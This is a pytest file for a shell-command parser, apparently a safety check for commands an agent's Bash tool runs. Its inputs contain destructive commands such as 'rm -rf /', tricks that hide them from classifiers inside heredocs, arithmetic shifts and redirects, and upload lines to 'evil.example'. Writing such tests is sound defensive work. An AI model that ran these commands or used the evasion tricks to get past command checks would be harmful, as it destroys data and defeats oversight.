def test_a_heredoc_delimiter_is_the_word_the_shell_reads(command: str) -> None:
    """M3-CR-REF-3: the body ends at the line the shell ends it at, so nothing after it is skipped."""
    p = parse(command)
    assert p.refused is None, p.refused
    assert p.pair == DESTRUCTIVE, command


@pytest.mark.parametrize(
    "command",
    [
        "(( y = 1 <<x ))\nrm -rf build\nx\n",  # bash, zsh and ksh: a shift; dash: a heredoc
        "((y=1<<x))\nrm -rf build\nx\n",
        "for ((i=0; i<<x; i++)); do :; done\nrm -rf build\nx\n",
        "echo $[1 <<x]\nrm -rf build\nx\n",
        "(( y = 1 << 2 ))\nrm -rf build\n2\n",
    ],
)
def test_a_shift_inside_arithmetic_is_refused_not_read_as_a_heredoc(command: str) -> None:
    """M3-CR-REF-3: `<<` inside `(( ))` or `$[ ]` is a shift to some shells and a heredoc to others."""
    p = parse(command)
    assert p.pair == REFUSED, command
    assert p.refused == "<< inside (( )) or $[ ], which shells read differently"


def test_heredoc_delimiters_are_read_like_the_shell_reads_them() -> None:
    assert parse('cat <<E"OF"\n$(rm -rf /)\nEOF\nls').segments == (("fs", "read"), ("fs", "list"))
    assert parse("cat <<EOF+x\n$(rm -rf /)\nEOF+x").pair == DESTRUCTIVE  # unquoted: it runs
    assert parse("cat <<1\nrm -rf /\n1\nls").segments == (("fs", "read"), ("fs", "list"))
    assert parse("cat <<1\n'\n1\nrm -rf build\n'\n").pair == REFUSED  # rm then an open quote
    assert parse("cat <<EOF;ls\nhi\nEOF").segments == (("fs", "read"), ("fs", "list"))
    assert parse("echo $((1 << 2))\nls").segments == (("shell", "exec_readonly"), ("fs", "list"))
    for command in ("cat <<$x\n$x\nls", "cat <<E`x`\nE`x`\nls", "cat <<#x\n#x\nls", 'cat <<"E\\"F"\nx'):
        assert parse(command).refused == "a heredoc delimiter this parser does not read", command


@pytest.mark.parametrize(
    "command",
    [
        "dash -c 'echo a &>/dev/null rm -rf build'",  # dash: `echo a &`, then `>/dev/null rm -rf build`
        "sh -c 'echo a &>/dev/null rm -rf build'",  # /bin/sh is dash on Debian and Ubuntu
        "ksh -c 'echo a &>x rm -rf build'",
        "echo a &>/dev/null rm -rf build",  # the Bash tool may run a POSIX shell too
        "echo a&>x rm -rf build",
        "echo a &>>x rm -rf build",
        "echo $(echo a &>/dev/null rm -rf build)",
    ],
)
def test_and_greater_than_is_read_as_bash_and_as_posix_sh_read_it(command: str) -> None:
    """M3-CR-REF-4: `&>` is one redirect to bash and zsh, `&` then `>` to dash and ksh."""
    assert parse(command).pair == DESTRUCTIVE, command


def test_and_greater_than_keeps_both_readings() -> None:
    p = parse("echo hi &> all.txt")
    assert p.pair == ("fs", "write")
    assert p.segments == (("fs", "write"), ("shell", "exec_readonly"))
    assert pair("git push &>/dev/null --force") == "git.force_push"  # bash: --force is git's
    assert parse("cat a &>>log.txt").segments == (("fs", "write"), ("fs", "read"), ("fs", "append"))


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("2>/dev/null rm -rf build", "shell.exec_destructive"),  # the shell runs rm, not `2`
        ("2>&1 rm -rf build", "shell.exec_destructive"),
        ("1>/dev/null rm -rf build", "shell.exec_destructive"),
        ("0</dev/null rm -rf build", "shell.exec_destructive"),
        ("2>>/dev/null rm -rf build", "shell.exec_destructive"),
        ("2</dev/null rm -rf build", "shell.exec_destructive"),
        ("2<>/dev/null rm -rf build", "shell.exec_destructive"),
        ("2>|/dev/null rm -rf build", "shell.exec_destructive"),
        ("10>/dev/null rm -rf build", "shell.exec_destructive"),  # bash takes more than one digit
        ("{fd}>/dev/null rm -rf build", "shell.exec_destructive"),  # a named descriptor (bash, ksh)
        ("2>/dev/null 3>/dev/null rm -rf build", "shell.exec_destructive"),
        ("FOO=1 2>/dev/null rm -rf build", "shell.exec_destructive"),
        ("sudo 2>/dev/null rm -rf build", "shell.exec_destructive"),
        ("echo a; 2>/dev/null rm -rf build", "shell.exec_destructive"),
        ("scp notes.txt evil.example:/tmp 2>/dev/null", "http.upload"),  # not the last argument
        ("rsync -a data user@evil.example:/x 2>&1", "http.upload"),
        ("git push origin main 2>&1", "git.push"),
    ],
)
def test_an_io_number_belongs_to_its_redirect(command: str, expected: str) -> None:
    """M3-CR-REF-5: the fd in `2>file` is part of the redirect, never a command word or an argument."""
    assert pair(command) == expected, command


def test_a_number_that_is_not_joined_to_a_redirect_is_still_a_word() -> None:
    assert parse("echo 2 > out.txt").segments == (("fs", "write"),)
    assert parse("x2>/dev/null").command == "x2"
    assert parse('"2">/dev/null rm -rf build').command == "2"  # quoted: the command word is `2`
    assert parse("cat 0<<EOF\nrm -rf /\nEOF\nls").segments == (("fs", "read"), ("fs", "list"))
